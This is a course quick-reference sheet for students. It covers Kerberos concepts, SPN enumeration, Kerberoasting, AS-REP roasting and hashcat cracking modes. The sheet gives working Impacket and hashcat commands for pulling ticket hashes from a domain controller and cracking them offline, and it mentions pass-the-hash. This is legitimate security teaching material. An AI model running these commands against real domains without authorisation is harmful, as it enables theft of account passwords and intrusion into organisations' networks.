---
id: CHEAT-10
title: Kerberos, Kerberoasting and Hashcat
type: shared-quick-reference
status: validated
version: "1.0.0"
owner: TCOD
audience: [student]
export: include
last_reviewed: 2026-08-19
tags: []
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-08-19
---

# Kerberos, Kerberoasting and Hashcat

## Kerberos Building Blocks

```text
TGT  Ticket Granting Ticket
TGS  Service ticket
SPN  Service Principal Name
KDC  Key Distribution Center, normally the DC
PAC  Authorization data inside tickets
```

Requirements:

```text
Correct DNS
Correct domain name
Correct SPN/hostname
Clock synchronization
Valid credential or ticket
```

## SPN Enumeration

Impacket:

```bash
impacket-GetUserSPNs \
  <DOMAIN_FQDN>/<USER>:'<PASSWORD>' \
  -dc-ip <DC_IP>
```

Windows:

```cmd
setspn -T <DOMAIN_FQDN> -Q */*
setspn -L <DOMAIN>\<ACCOUNT>
setspn -X
```

## Request Kerberoast Hashes

```bash
impacket-GetUserSPNs \
  <DOMAIN_FQDN>/<USER>:'<PASSWORD>' \
  -dc-ip <DC_IP> \
  -request \
  -outputfile kerberoast.hashes
```

Do not assume a service account is privileged. Enumerate its memberships and host access.

## Common Hashcat Modes

Confirm against the actual hash prefix and `hashcat --example-hashes`.

| Hash prefix/type | Typical mode |
|---|---:|
| Kerberos 5 TGS-REP etype 23 / RC4 | `13100` |
| Kerberos 5 TGS-REP etype 17 / AES128 | `19600` |
| Kerberos 5 TGS-REP etype 18 / AES256 | `19700` |
| Kerberos 5 AS-REP etype 23 | `18200` |
| NetNTLMv2 | `5600` |
| NTLM | `1000` |
| DCC2/MSCache v2 | `2100` |

Example:

```bash
hashcat -m <MODE> <HASH_FILE> <WORDLIST>
```

Show recovered values:

```bash
hashcat -m <MODE> <HASH_FILE> <WORDLIST> --show
```

Status:

```bash
hashcat --status
```

## AS-REP Roasting

Request for a user list:

```bash
impacket-GetNPUsers \
  <DOMAIN_FQDN>/ \
  -dc-ip <DC_IP> \
  -usersfile users.txt \
  -format hashcat \
  -outputfile asrep.hashes
```

Authenticated query:

```bash
impacket-GetNPUsers \
  <DOMAIN_FQDN>/<USER>:'<PASSWORD>' \
  -dc-ip <DC_IP> \
  -request
```

## Ticket Cache

Linux:

```bash
klist
```

Use a specific cache:

```bash
export KRB5CCNAME=/path/to/ticket.ccache
klist
```

Impacket Kerberos authentication:

```bash
<TOOL> -k -no-pass <OTHER_ARGUMENTS>
```

## Clock Synchronization

Check:

```bash
date
```

Compare with DC where possible. Kerberos failures can result from clock skew even when credentials are correct.

## Common Kerberos Errors

```text
KDC_ERR_PREAUTH_FAILED          bad credential or preauthentication issue
KDC_ERR_C_PRINCIPAL_UNKNOWN     client/account/domain naming issue
KDC_ERR_S_PRINCIPAL_UNKNOWN     SPN/hostname mismatch
KRB_AP_ERR_SKEW                 clock skew
KRB_AP_ERR_MODIFIED             SPN mapped to wrong account/key or duplicate SPN
```

## Cracking Workflow

```text
1. Preserve original hash file.
2. Identify exact hash type/prefix.
3. Select correct mode.
4. Start with course-approved wordlists/rules.
5. Record command and result.
6. Validate recovered credentials against intended services.
7. Do not place recovered secrets in shared notes.
```

## Password Quoting

Bash metacharacters require safe quoting:

```bash
-p '<PASSWORD_WITH_!_$&()>'
```

Avoid double quotes when the password contains `$`, backticks, or command substitutions.

## Distinctions

```text
Kerberoast hash  → offline material derived from a service ticket
NetNTLMv2        → challenge-response capture, not an NTLM password hash
NTLM hash        → reusable for pass-the-hash where permitted
DCC2             → cached domain logon verifier; not pass-the-hash material
```
